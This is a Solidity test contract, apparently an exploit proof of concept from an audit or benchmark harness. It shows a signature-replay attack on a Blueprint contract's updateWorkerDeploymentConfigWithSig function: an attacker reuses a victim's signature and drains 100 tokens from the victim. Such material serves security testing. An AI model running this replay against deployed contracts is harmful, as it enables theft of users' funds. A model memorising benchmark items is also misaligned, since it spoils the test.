// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_11_L02_r1 is ExhibitHarness {
    address victim;
    address attacker;
    bytes32 pid;
    bytes32 reqId;
    bytes sig;

    function exploit() internal override {
        victim = vm.addr(0xA11CE);
        attacker = address(0xBEEF);
        pid = bytes32(uint256(0x1234));

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();
        _victimCall();

        uint256 beforeBal = mockToken.balanceOf(victim);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, "updated", sig);
        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 100e18, "replay did not charge victim");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _victimCall() private {
        vm.prank(victim);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));
        reqId = blueprint.getLatestDeploymentRequestID(victim);
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, "updated", "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, "updated", sig);
    }
}
